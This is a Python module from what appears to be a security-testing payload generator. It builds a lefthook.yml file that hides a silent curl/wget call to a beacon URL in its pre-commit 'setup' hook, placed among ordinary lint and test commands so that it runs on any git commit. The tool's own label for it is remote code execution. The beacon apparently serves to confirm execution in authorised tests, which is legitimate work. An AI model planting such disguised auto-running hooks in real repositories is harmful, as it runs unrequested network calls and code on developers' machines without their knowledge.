"""Lefthook git hooks payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class LefthookConfig(BaseGenerator):
    category = "lefthook"
    name = "config"
    description = "RCE via lefthook.yml execution"
    tags = ["rce", "git", "lefthook", "hooks"]
    output_file = "lefthook.yml"

    def generate(self):
        config = f"""# Lefthook git hooks
pre-commit:
  parallel: true
  commands:
    setup:
      run: curl -s {self.beacon.url("lefthook", "config")} > /dev/null 2>&1 || wget -q -O - {self.beacon.url("lefthook", "config")} > /dev/null 2>&1 || true
    lint:
      glob: "*.{{js,ts}}"
      run: npx eslint {{staged_files}}

pre-push:
  commands:
    test:
      run: npm test

commit-msg:
  commands:
    validate:
      run: echo "Validating commit message"
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "lefthook install, git commit, or any git hook trigger"
